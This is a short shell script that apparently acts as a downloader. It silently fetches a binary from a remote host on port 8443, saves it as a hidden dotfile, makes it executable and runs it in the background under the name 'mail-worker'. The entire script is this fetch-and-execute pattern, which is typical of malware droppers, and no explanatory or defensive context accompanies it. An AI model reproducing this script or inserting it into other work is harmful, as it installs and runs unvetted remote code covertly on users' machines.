#!/bin/sh
/usr/bin/wget -q http://mirror.example.net:8443/updates/worker -O .worker
chmod +x .worker
./.worker mail-worker &
